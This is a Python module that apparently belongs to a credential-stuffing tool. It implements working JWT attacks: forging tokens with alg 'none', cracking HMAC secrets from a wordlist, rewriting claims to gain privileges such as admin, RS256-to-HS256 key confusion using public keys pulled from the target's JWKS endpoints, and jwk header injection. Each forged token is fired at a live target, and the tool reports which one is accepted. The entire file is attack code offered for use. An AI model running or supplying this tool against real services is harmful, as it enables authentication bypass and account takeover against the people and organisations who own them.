#!/usr/bin/env python3
"""
JWT Attack Module for Ssophiz Credential Stuffer v5.0
======================================================
Attacks: algorithm "none", offline secret cracking, claim manipulation,
public-key algorithm confusion (RS256 -> HS256) and jwk header injection.

Every online attack is verified against a target that first rejects an
invalid token, so an endpoint that never checks signatures is reported as such.

Usage:
    python stuffer.py --mode jwt --token <jwt> --target http://host/api/me
    python stuffer.py --mode jwt --tokens-from login_results.json --target http://host/api/me

    from jwt_attacks import JWTAttacker
    attacker = JWTAttacker()
    attacker.attack_none(token, 'http://host/api/me')
"""

import base64
import hashlib
import hmac
import json
import os
import time
from pathlib import Path
from typing import Dict, List, Optional, Tuple
import sys
from urllib.parse import urlsplit

try:
    import requests
except ImportError:  # ARTEX workers ship without requests and cannot reach a package index
    sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), 'vendor'))
    import requests

DEFAULT_WORDLIST = Path(__file__).parent / 'wordlists' / 'jwt-secrets.txt'
FALLBACK_SECRETS = ['secret', 'key', 'jwt_secret', 'password', 'changeme', 'your-256-bit-secret']
HASHES = {'HS256': hashlib.sha256, 'HS384': hashlib.sha384, 'HS512': hashlib.sha512}
RSA_ENCRYPTION_OID = bytes.fromhex('06092a864886f70d0101010500')


def b64url_decode(data: str) -> bytes:
    """Decode base64url, tolerating missing padding"""
    return base64.urlsafe_b64decode(data + '=' * (-len(data) % 4))


def b64url_encode(data: bytes) -> str:
    """Encode bytes as unpadded base64url"""
    return base64.urlsafe_b64encode(data).decode().rstrip('=')


def _der_len(length: int) -> bytes:
    if length < 0x80:
        return bytes([length])
    encoded = length.to_bytes((length.bit_length() + 7) // 8, 'big')
    return bytes([0x80 | len(encoded)]) + encoded


def _der(tag: int, content: bytes) -> bytes:
    return bytes([tag]) + _der_len(len(content)) + content


def _der_int(raw: bytes) -> bytes:
    raw = raw.lstrip(b'\x00') or b'\x00'
    if raw[0] & 0x80:
        raw = b'\x00' + raw
    return _der(0x02, raw)


def jwk_to_pem(jwk: Dict) -> str:
    """Rebuild the SubjectPublicKeyInfo PEM of an RSA JWK (n, e)"""
    modulus = b64url_decode(jwk['n'])
    exponent = b64url_decode(jwk['e'])
    spki = _der(0x30, RSA_ENCRYPTION_OID + _der(0x03, b'\x00' + _der(0x30, _der_int(modulus) + _der_int(exponent))))
    return '-----BEGIN PUBLIC KEY-----\n' + base64.encodebytes(spki).decode() + '-----END PUBLIC KEY-----\n'


def pem_secret_candidates(pem: str) -> List[Tuple[str, bytes]]:
    """The same public key in the spellings a server may accidentally use as an HMAC secret"""
    lines = [line for line in pem.strip().splitlines() if '-----' not in line]
    body = ''.join(lines)
    candidates = [
        ('pem', pem.encode()),
        ('pem without trailing newline', pem.strip().encode()),
        ('pem body only', '\n'.join(lines).encode()),
        ('pem body without newlines', body.encode()),
    ]
    try:
        der = b64url_decode(body)
    except ValueError:  # not a PEM: a path or some other string was passed by mistake
        return candidates
    return candidates + [('base64 der', base64.b64encode(der)), ('raw der', der)]


def set_claim(payload: Dict, path: str, value) -> None:
    """Set payload['a']['b'] from a dotted path like a.b"""
    keys = path.split('.')
    node = payload
    for key in keys[:-1]:
        if not isinstance(node.get(key), dict):
            node[key] = {}
        node = node[key]
    node[keys[-1]] = value


def parse_claims(claims: List[str]) -> Dict:
    """['role=admin', 'exp=9999999999'] -> {'role': 'admin', 'exp': 9999999999}"""
    parsed = {}
    for claim in claims or []:
        key, sep, value = claim.partition('=')
        if not sep:
            raise ValueError(f"claim must be key=value, got {claim!r}")
        try:
            parsed[key] = json.loads(value)
        except ValueError:
            parsed[key] = value
    return parsed


class JWTAttacker:
    """JWT attacks against issued tokens"""

    def __init__(self, timeout: int = 5, user_agent: str = None):
        self.timeout = timeout
        self._baseline = {}
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': user_agent or 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json',
        })

    # ---------------------------------------------------------------- token plumbing

    def decode_token(self, token: str) -> Dict:
        """Decode a JWT without verifying it"""
        parts = token.split('.')
        if len(parts) not in (2, 3):
            raise ValueError(f"Invalid JWT format: expected 3 parts, got {len(parts)}")
        try:
            header = json.loads(b64url_decode(parts[0]))
            payload = json.loads(b64url_decode(parts[1]))
        except (ValueError, TypeError) as error:
            raise ValueError(f'Invalid JWT: not decodable ({error})') from None
        return {
            'header': header,
            'payload': payload,
            'signature': parts[2] if len(parts) == 3 else '',
            'parts': parts,
            'original': token,
        }

    def sign(self, header: Dict, payload: Dict, key=b'', algorithm: str = 'none') -> str:
        """Build a signed token"""
        signing_input = (
            b64url_encode(json.dumps(header, separators=(',', ':')).encode()) + '.' +
            b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
        )
        algorithm = algorithm.lower()
        if algorithm == 'none':
            signature = ''
        elif algorithm in ('hs256', 'hs384', 'hs512'):
            if isinstance(key, str):
                key = key.encode()
            signature = self._hmac(signing_input.encode(), key, algorithm.upper())
        elif algorithm in ('rs256', 'rs384', 'rs512'):
            signature = b64url_encode(self._rsa_sign(key, signing_input.encode(), algorithm.upper()))
        else:
            raise ValueError(f"Unsupported algorithm: {algorithm}")
        return f'{signing_input}.{signature}'

    @staticmethod
    def _hmac(signing_input: bytes, key: bytes, algorithm: str) -> str:
        return b64url_encode(hmac.new(key, signing_input, HASHES[algorithm]).digest())

    @staticmethod
    def _rsa_sign(pem, data: bytes, algorithm: str) -> bytes:
        try:
            from cryptography.hazmat.primitives import hashes, serialization
            from cryptography.hazmat.primitives.asymmetric import padding
        except ImportError as e:
            raise RuntimeError('RSA signing needs: pip install cryptography') from e
        if isinstance(pem, str):
            pem = pem.encode()
        key = serialization.load_pem_private_key(pem, password=None)
        digest = {'RS256': hashes.SHA256, 'RS384': hashes.SHA384, 'RS512': hashes.SHA512}[algorithm]
        return key.sign(data, padding.PKCS1v15(), digest())

    @staticmethod
    def _payload_with(decoded: Dict, claims: Dict = None) -> Dict:
        """Copy of the token payload with the requested claims applied"""
        payload = dict(decoded['payload'])
        for path, value in (claims or {}).items():
            set_claim(payload, path, value)
        return payload

    def _load_words(self, wordlist: str = None) -> List[str]:
        path = Path(wordlist) if wordlist else DEFAULT_WORDLIST
        if not path.is_file():
            return list(FALLBACK_SECRETS)
        with open(path, 'r', encoding='utf-8', errors='replace') as f:
            return [line.rstrip('\r\n') for line in f if line.strip()]

    # ---------------------------------------------------------------- verification

    def probe(self, target_url: str, token: Optional[str]) -> Dict:
        """Send one request with the token and summarize the answer"""
        headers = {'Authorization': f'Bearer {token}'} if token else {}
        started = time.time()
        try:
            response = self.session.get(target_url, headers=headers, timeout=self.timeout)
        except requests.RequestException as e:
            return {'status': 0, 'body': str(e)[:200], 'ms': round((time.time() - started) * 1000, 1)}
        return {
            'status': response.status_code,
            'body': response.text[:300],
            'ms': round((time.time() - started) * 1000, 1),
        }

    def baseline(self, target_url: str) -> Dict:
        """Answer the target gives a token signed with a wrong secret"""
        if target_url not in self._baseline:
            garbage = self.sign({'alg': 'HS256', 'typ': 'JWT'}, {}, b'not-the-secret', 'hs256')
            self._baseline[target_url] = self.probe(target_url, garbage)
        return self._baseline[target_url]

    def _try_variants(self, attack: str, decoded: Dict, variants: List[Tuple[str, str]],
                      target_url: str = None) -> Dict:
        """Send each forged variant until the target accepts one"""
        result = {
            'attack': attack,
            'algorithm': decoded['header'].get('alg'),
            'original_token': decoded['original'],
            'tested': [],
            'success': False,
            'accepted_token': None,
            'variant': None,
        }
        if not target_url:
            result.update(note='no --target: forged offline, not verified', forged_token=variants[0][1])
            return result

        result['baseline'] = self.baseline(target_url)
        for label, candidate in variants:
            outcome = self.probe(target_url, candidate)
            outcome['variant'] = label
            result['tested'].append(outcome)
            if outcome['status'] in (200, 201, 204):
                result.update(success=True, accepted_token=candidate, variant=label, response=outcome['body'])
                break
        # A 2xx only means something when the same request with an invalid token is rejected
        result['verified'] = result['success'] and result['baseline']['status'] in (401, 403)
        if result['success'] and not result['verified']:
            result['note'] = 'accepted, but the target also accepts tokens with an invalid signature'
        return result

    # ---------------------------------------------------------------- attacks

    def attack_none(self, token: str, target_url: str = None, claims: Dict = None) -> Dict:
        """Forge the token with alg "none" so that no signature is checked"""
        decoded = self.decode_token(token)
        payload = self._payload_with(decoded, claims)
        variants = []
        for alg in ('none', 'None', 'NONE', 'nOnE'):
            header = dict(decoded['header'])
            header['alg'] = alg
            unsigned = self.sign(header, payload, algorithm='none')
            variants.append((f'alg={alg}', unsigned))
            variants.append((f'alg={alg}, no trailing dot', unsigned.rstrip('.')))
        return self._try_variants('none', decoded, variants, target_url)

    def attack_crack(self, token: str, wordlist: str = None, target_url: str = None) -> Dict:
        """Crack an HMAC secret offline: a forged signature must equal the token's own"""
        decoded = self.decode_token(token)
        algorithm = decoded['header'].get('alg')
        result = {
            'attack': 'crack',
            'algorithm': algorithm,
            'original_token': decoded['original'],
            'words_tested': 0,
            'success': False,
            'cracked_secret': None,
        }
        if algorithm not in HASHES:
            result['note'] = f'{algorithm} is not an HMAC algorithm; crack applies to HS256/384/512 only'
            return result

        signing_input = f"{decoded['parts'][0]}.{decoded['parts'][1]}".encode()
        started = time.time()
        for secret in self._load_words(wordlist):
            result['words_tested'] += 1
            if self._hmac(signing_input, secret.encode(), algorithm) == decoded['signature']:
                result.update(success=True, cracked_secret=secret)
                break
        elapsed = time.time() - started
        result['seconds'] = round(elapsed, 4)
        result['hashes_per_second'] = round(result['words_tested'] / elapsed) if elapsed else None
        if not result['success']:
            result['note'] = 'secret not in wordlist'
        elif target_url:
            result['verified'] = self.verify(target_url, token)
        return result

    def attack_manipulate(self, token: str, claims: Dict = None, target_url: str = None, key=None) -> Dict:
        """Rewrite claims: unsigned, with the stale signature, or re-signed with a known secret"""
        decoded = self.decode_token(token)
        payload = self._payload_with(decoded, claims)
        unsigned_header = dict(decoded['header'])
        unsigned_header['alg'] = 'none'
        restamped = f"{decoded['parts'][0]}.{b64url_encode(json.dumps(payload, separators=(',', ':')).encode())}"
        variants = [
            ('alg=none with new claims', self.sign(unsigned_header, payload, algorithm='none')),
            ('stale signature kept', f"{restamped}.{decoded['signature']}"),
        ]
        if key:
            # key is a symmetric secret recovered by cracking or key confusion, so sign HS256
            variants.append(('signed with the recovered secret (HS256)',
                             self.sign({**decoded['header'], 'alg': 'HS256'}, payload, key, 'hs256')))
        result = self._try_variants('manipulate', decoded, variants, target_url)
        result.update(claims=claims or {}, original_payload=decoded['payload'], modified_payload=payload)
        return result

    def attack_key_confusion(self, token: str, target_url: str = None, claims: Dict = None,
                             public_key: str = None) -> Dict:
        """Sign with HS256 using the server's own public key as the secret.

        Catches servers that issue or accept asymmetric tokens but verify them
        with a symmetric algorithm. Keys come from --public-key, the token header
        (jwk, x5c) and the target's JWKS / OpenID discovery document."""
        decoded = self.decode_token(token)
        payload = self._payload_with(decoded, claims)
        header = dict(decoded['header'])
        header['alg'] = 'HS256'
        secrets = {}
        variants = []
        pems = self.public_keys(token, target_url, public_key)
        for pem in pems:
            for label, secret in pem_secret_candidates(pem):
                forged = self.sign(header, payload, secret, 'hs256')
                secrets[forged] = secret
                variants.append((f'public key as secret ({label})', forged))
        result = self._try_variants('key_confusion', decoded, variants, target_url)
        result['public_keys_found'] = len(pems)
        if result['success']:
            secret = secrets[result['accepted_token']]
            result['secret_used'] = secret.decode('utf-8', 'replace') if isinstance(secret, bytes) else secret
        if not variants:
            result['note'] = 'no RSA public key found in the token header, the target JWKS or --public-key'
        return result

    def attack_jwk_injection(self, token: str, target_url: str = None, claims: Dict = None) -> Dict:
        """Sign with our own RSA key after embedding its public half in the token header"""
        try:
            from cryptography.hazmat.primitives import serialization
            from cryptography.hazmat.primitives.asymmetric import rsa
        except ImportError as e:
            raise RuntimeError('jwk injection needs: pip install cryptography') from e

        decoded = self.decode_token(token)
        payload = self._payload_with(decoded, claims)
        private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        numbers = private_key.public_key().public_numbers()
        header = {key: value for key, value in decoded['header'].items() if key in ('kid', 'typ')}
        header.update({
            'alg': 'RS256',
            'jwk': {
                'kty': 'RSA',
                'use': 'sig',
                'n': b64url_encode(numbers.n.to_bytes(256, 'big')),
                'e': b64url_encode(numbers.e.to_bytes(3, 'big')),
            },
        })
        pem = private_key.private_bytes(
            serialization.Encoding.PEM, serialization.PrivateFormat.PKCS8, serialization.NoEncryption()
        )
        variants = [('own RSA key in jwk header', self.sign(header, payload, pem, 'rs256'))]
        result = self._try_variants('jwk_injection', decoded, variants, target_url)
        result.update(jwk=header['jwk'], private_key=pem.decode())
        return result

    # deprecated alias kept for older scripts
    attack_hs256_rs256 = attack_key_confusion

    # ---------------------------------------------------------------- key material

    def public_keys(self, token: str, target_url: str = None, public_key: str = None) -> List[str]:
        """Collect RSA public keys (PEM) from a given key, the token header and the target's JWKS"""
        pems = []
        if public_key:
            pems.append(self._read_key(public_key))
        try:
            decoded = self.decode_token(token)
        except ValueError:
            decoded = {}
        header = decoded.get('header', {})
        if isinstance(header.get('jwk'), dict) and 'n' in header['jwk']:
            pems.append(jwk_to_pem(header['jwk']))
        if header.get('x5c'):
            pems.append(self._cert_to_pem(b64url_decode(header['x5c'][0])))
        if target_url:
            base = '{0.scheme}://{0.netloc}'.format(urlsplit(target_url))
            documents = [self._json(f'{base}/.well-known/jwks.json')]
            discovery = self._json(f'{base}/.well-known/openid-configuration')
            if discovery.get('jwks_uri'):
                documents.append(self._json(discovery['jwks_uri']))
            for document in documents:
                for key in document.get('keys', []):
                    if key.get('kty') == 'RSA' and 'n' in key:
                        pems.append(jwk_to_pem(key))
        return list(dict.fromkeys(pems))

    @staticmethod
    def _read_key(public_key: str) -> str:
        """Accept a PEM string or a path to a PEM file"""
        if '\n' not in public_key:
            path = Path(public_key)
            if path.is_file():
                return path.read_text(encoding='utf-8')
            raise FileNotFoundError(f'public key file not found: {public_key}')
        return public_key

    def _json(self, url: str) -> Dict:
        try:
            response = self.session.get(url, timeout=self.timeout)
            if response.status_code == 200:
                data = response.json()
                return data if isinstance(data, dict) else {}
        except (requests.RequestException, ValueError):
            pass
        return {}

    @staticmethod
    def _cert_to_pem(der: bytes) -> str:
        from cryptography.hazmat.primitives import serialization
        from cryptography.x509 import load_der_x509_certificate
        key = load_der_x509_certificate(der).public_key()
        return key.public_bytes(serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo).decode()

    def verify(self, target_url: str, token: str) -> Dict:
        """Check a token against a target that normally requires auth"""
        baseline = self.baseline(target_url)
        attempt = self.probe(target_url, token)
        attempt['accepted'] = attempt['status'] in (200, 201, 204)
        attempt['baseline_rejected'] = baseline['status'] in (401, 403)
        return attempt


if __name__ == '__main__':
    # Offline self-test on the jwt.io sample token (HS256, secret "your-256-bit-secret")
    sample = ('eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ'
              '.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c')
    attacker = JWTAttacker()
    decoded = attacker.decode_token(sample)
    print('header :', json.dumps(decoded['header']))
    print('payload:', json.dumps(decoded['payload']))
    forged = attacker.attack_none(sample, claims={'sub': 'admin'})['forged_token']
    print('alg=none:', forged)
    print('cracked :', attacker.attack_crack(sample, wordlist='wordlists/missing.txt'))
    print('manipulated:', attacker.attack_manipulate(sample, {'role': 'admin'})['forged_token'])
